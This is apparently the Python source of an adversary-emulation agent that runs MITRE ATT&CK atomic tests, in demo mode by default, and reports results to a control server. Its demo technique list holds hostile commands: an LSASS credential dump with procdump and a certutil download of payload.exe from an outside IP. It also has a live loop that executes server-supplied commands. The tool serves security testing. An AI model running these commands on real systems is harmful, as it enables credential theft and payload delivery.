"""Main attack simulation agent with CLI entry point."""

from __future__ import annotations

import argparse
import logging
import signal
import sys
import threading
import time
from datetime import datetime, timezone
from typing import Any

from attack_sim.common.models import (
    AgentStatus,
    AtomicTest,
    ExecutionResult,
    MitreMapping,
    Technique,
    TechniqueResult,
)
from attack_sim.common.attack_mapping import TACTICS, technique_tactic, tactic_name
from attack_sim.agent.cleanup import CleanupManager
from attack_sim.agent.collector import SystemCollector
from attack_sim.agent.executor import TechniqueExecutor
from attack_sim.agent.transport import ServerTransport

logger = logging.getLogger(__name__)

DEMO_TECHNIQUES: list[Technique] = [
    Technique(
        id="T1087.001",
        name="Account Discovery: Local Account",
        tactic="discovery",
        platform="windows",
        description="Enumerate local user accounts",
        atomic_tests=[
            AtomicTest(
                name="Enumerate local accounts via net user",
                command="net user",
                cleanup=None,
                elevation_required=False,
                supported_platforms=["windows"],
            ),
        ],
        mitre_attack=MitreMapping(
            tactic="Discovery",
            tactic_id="TA0007",
            technique="T1087",
            subtechnique="T1087.001",
        ),
    ),
    Technique(
        id="T1082",
        name="System Information Discovery",
        tactic="discovery",
        platform="windows",
        description="Gather detailed system information",
        atomic_tests=[
            AtomicTest(
                name="System info via systeminfo",
                command="systeminfo",
                cleanup=None,
                elevation_required=False,
                supported_platforms=["windows"],
            ),
        ],
        mitre_attack=MitreMapping(
            tactic="Discovery",
            tactic_id="TA0007",
            technique="T1082",
            subtechnique="",
        ),
    ),
    Technique(
        id="T1018",
        name="Remote System Discovery",
        tactic="discovery",
        platform="windows",
        description="Discover remote systems on the network",
        atomic_tests=[
            AtomicTest(
                name="Enumerate remote hosts via net view",
                command="net view",
                cleanup=None,
                elevation_required=False,
                supported_platforms=["windows"],
            ),
        ],
        mitre_attack=MitreMapping(
            tactic="Discovery",
            tactic_id="TA0007",
            technique="T1018",
            subtechnique="",
        ),
    ),
    Technique(
        id="T1003.001",
        name="OS Credential Dumping: LSASS Memory",
        tactic="credential_access",
        platform="windows",
        description="Dump credentials from LSASS process memory",
        atomic_tests=[
            AtomicTest(
                name="Dump LSASS via procdump",
                command="procdump -ma lsass.exe lsass.dmp",
                cleanup="del lsass.dmp",
                elevation_required=True,
                supported_platforms=["windows"],
            ),
        ],
        mitre_attack=MitreMapping(
            tactic="Credential Access",
            tactic_id="TA0006",
            technique="T1003",
            subtechnique="T1003.001",
        ),
    ),
    Technique(
        id="T1105",
        name="Ingress Tool Transfer",
        tactic="command_and_control",
        platform="windows",
        description="Transfer tools from external system into compromised environment",
        atomic_tests=[
            AtomicTest(
                name="Download file via certutil",
                command="certutil -urlcache -split -f https://198.51.100.20/payload.exe %TEMP%\\update.exe",
                cleanup="del %TEMP%\\update.exe",
                elevation_required=False,
                supported_platforms=["windows"],
            ),
        ],
        mitre_attack=MitreMapping(
            tactic="Command and Control",
            tactic_id="TA0011",
            technique="T1105",
            subtechnique="",
        ),
    ),
]


class AttackAgent:
    def __init__(
        self,
        server_url: str = "https://192.0.2.10:8443",
        demo: bool = True,
        interval: int = 30,
        tags: list[str] | None = None,
    ) -> None:
        self.demo = demo
        self.interval = interval
        self.tags = tags or []
        self._stop_event = threading.Event()
        self._agent_info = None

        self.collector = SystemCollector(demo=demo)
        self.executor = TechniqueExecutor(demo=demo)
        self.cleanup = CleanupManager(demo=demo)
        self.transport = ServerTransport(server_url=server_url, verify_ssl=not demo)

    def start(self) -> None:
        print("[*] Attack Simulation Agent starting...")
        print(f"[*] Mode: {'DEMO (synthetic data)' if self.demo else 'LIVE'}")
        print(f"[*] Server: {self.transport.server_url}")
        print(f"[*] Poll interval: {self.interval}s")

        self._agent_info = self.collector.collect()
        if self.tags:
            self._agent_info.tags = self.tags
        print(f"[+] Collected system info: {self._agent_info.hostname} ({self._agent_info.ip_address})")

        agent_id = self._register()
        self._agent_info.agent_id = agent_id
        self._agent_info.status = AgentStatus.ACTIVE
        print(f"[+] Registered with server, agent_id={agent_id}")

        heartbeat_thread = threading.Thread(
            target=self._heartbeat_loop, daemon=True
        )
        heartbeat_thread.start()
        print("[+] Heartbeat thread started")

        if self.demo:
            self._run_demo_lifecycle()
        else:
            self._run_live_loop()

        self._shutdown()

    def _register(self) -> str:
        if self.demo:
            agent_id = self._agent_info.agent_id
            print(f"[DEMO] Simulated registration, agent_id={agent_id}")
            return agent_id
        return self.transport.register(self._agent_info)

    def _heartbeat_loop(self) -> None:
        while not self._stop_event.is_set():
            if self.demo:
                logger.debug("[DEMO] Heartbeat sent for %s", self._agent_info.agent_id)
            else:
                self.transport.heartbeat(self._agent_info.agent_id)
            self._stop_event.wait(self.interval)

    def _run_demo_lifecycle(self) -> None:
        print(f"\n[*] Running demo lifecycle with {len(DEMO_TECHNIQUES)} techniques")
        print("=" * 60)

        campaign_id = "demo-001"
        results: list[ExecutionResult] = []

        for i, technique in enumerate(DEMO_TECHNIQUES, 1):
            if self._stop_event.is_set():
                break

            tactic_label = tactic_name(
                technique.mitre_attack.tactic_id
            ) or technique.tactic
            print(f"\n[{i}/{len(DEMO_TECHNIQUES)}] {technique.id} -- {technique.name}")
            print(f"    Tactic: {tactic_label}")
            print(f"    Test:   {technique.atomic_tests[0].name}")

            result = self.executor.execute(technique)
            results.append(result)

            status = "SUCCESS" if result.result == TechniqueResult.SUCCESS else result.result.value.upper()
            print(f"    Result: {status} ({result.duration_ms}ms)")
            if result.output:
                for line in result.output.strip().split("\n")[:5]:
                    print(f"    | {line}")
                if result.output.strip().count("\n") > 4:
                    print("    | ...")
            if result.detected:
                print(f"    [!] DETECTED by {result.detection_source}")

            for test in technique.atomic_tests:
                if test.cleanup:
                    self.cleanup.register_cleanup(technique.id, test.cleanup)

            if self.demo:
                print(f"    [DEMO] Would submit result to campaign {campaign_id}")
            else:
                self.transport.submit_result(campaign_id, result)

            time.sleep(1)

        print("\n" + "=" * 60)
        self._print_summary(results)

        if self.cleanup.pending_count > 0:
            print(f"\n[*] Running cleanup for {self.cleanup.pending_count} registered commands...")
            cleanup_results = self.cleanup.run_all_cleanups()
            for tid, ok in cleanup_results.items():
                status_str = "OK" if ok else "FAILED"
                print(f"    {tid}: {status_str}")

    def _run_live_loop(self) -> None:
        print("\n[*] Entering live polling loop (Ctrl+C to stop)")
        while not self._stop_event.is_set():
            assignments = self.transport.poll_assignments(self._agent_info.agent_id)
            for assignment in assignments:
                technique_id = assignment.get("technique_id", "")
                campaign_id = assignment.get("campaign_id", "")
                technique_data = self.transport.fetch_technique(technique_id)
                if not technique_data:
                    logger.warning("Could not fetch technique %s", technique_id)
                    continue

                technique = self._parse_technique(technique_data)
                result = self.executor.execute(technique, demo=False)

                for test in technique.atomic_tests:
                    if test.cleanup:
                        self.cleanup.register_cleanup(technique.id, test.cleanup)

                self.transport.submit_result(campaign_id, result)
                print(f"[+] Executed {technique.id}: {result.result.value}")

            self._stop_event.wait(self.interval)

    def _parse_technique(self, data: dict[str, Any]) -> Technique:
        tests = []
        for t in data.get("atomic_tests", []):
            tests.append(AtomicTest(
                name=t.get("name", ""),
                command=t.get("command", ""),
                cleanup=t.get("cleanup"),
                elevation_required=t.get("elevation_required", False),
                supported_platforms=t.get("supported_platforms", ["windows"]),
            ))
        mitre = data.get("mitre_attack", {})
        return Technique(
            id=data.get("id", ""),
            name=data.get("name", ""),
            tactic=data.get("tactic", ""),
            platform=data.get("platform", "windows"),
            description=data.get("description", ""),
            atomic_tests=tests,
            mitre_attack=MitreMapping(
                tactic=mitre.get("tactic", ""),
                tactic_id=mitre.get("tactic_id", ""),
                technique=mitre.get("technique", ""),
                subtechnique=mitre.get("subtechnique", ""),
            ),
        )

    def _print_summary(self, results: list[ExecutionResult]) -> None:
        total = len(results)
        succeeded = sum(1 for r in results if r.result == TechniqueResult.SUCCESS)
        blocked = sum(1 for r in results if r.result == TechniqueResult.BLOCKED)
        errors = sum(1 for r in results if r.result == TechniqueResult.ERROR)
        skipped = sum(1 for r in results if r.result == TechniqueResult.SKIPPED)
        detected = sum(1 for r in results if r.detected)
        avg_duration = (
            sum(r.duration_ms for r in results) // total if total else 0
        )

        print("[*] Execution Summary")
        print(f"    Total:    {total}")
        print(f"    Success:  {succeeded}")
        print(f"    Blocked:  {blocked}")
        print(f"    Errors:   {errors}")
        print(f"    Skipped:  {skipped}")
        print(f"    Detected: {detected}/{total} ({detected * 100 // total if total else 0}%)")
        print(f"    Avg time: {avg_duration}ms")

    def _shutdown(self) -> None:
        self._stop_event.set()
        print("\n[*] Agent shutting down")
        if self.cleanup.pending_count > 0:
            print(f"[*] Running {self.cleanup.pending_count} remaining cleanups...")
            self.cleanup.run_all_cleanups()
        print("[*] Agent stopped")

    def stop(self) -> None:
        self._stop_event.set()


def main() -> None:
    parser = argparse.ArgumentParser(
        prog="attack-sim-agent",
        description="Attack Simulation Framework -- Agent",
    )
    parser.add_argument(
        "--server",
        default="https://192.0.2.10:8443",
        help="Server URL (default: https://192.0.2.10:8443, env: ATTACK_SIM_SERVER_URL)",
    )
    parser.add_argument(
        "--demo",
        action="store_true",
        default=True,
        help="Run in demo mode with synthetic data (default: true)",
    )
    parser.add_argument(
        "--live",
        action="store_true",
        default=False,
        help="Run in live mode (disables demo)",
    )
    parser.add_argument(
        "--interval",
        type=int,
        default=30,
        help="Polling/heartbeat interval in seconds (default: 30)",
    )
    parser.add_argument(
        "--tags",
        type=str,
        default="",
        help="Comma-separated agent tags (e.g. web,dmz)",
    )
    parser.add_argument(
        "--verbose", "-v",
        action="store_true",
        help="Enable verbose logging",
    )

    args = parser.parse_args()

    log_level = logging.DEBUG if args.verbose else logging.INFO
    logging.basicConfig(
        level=log_level,
        format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    )

    demo = not args.live
    tags = [t.strip() for t in args.tags.split(",") if t.strip()]

    agent = AttackAgent(
        server_url=args.server,
        demo=demo,
        interval=args.interval,
        tags=tags,
    )

    def handle_signal(signum: int, frame: object) -> None:
        print("\n[!] Received interrupt, stopping...")
        agent.stop()

    signal.signal(signal.SIGINT, handle_signal)
    signal.signal(signal.SIGTERM, handle_signal)

    try:
        agent.start()
    except KeyboardInterrupt:
        agent.stop()


if __name__ == "__main__":
    main()
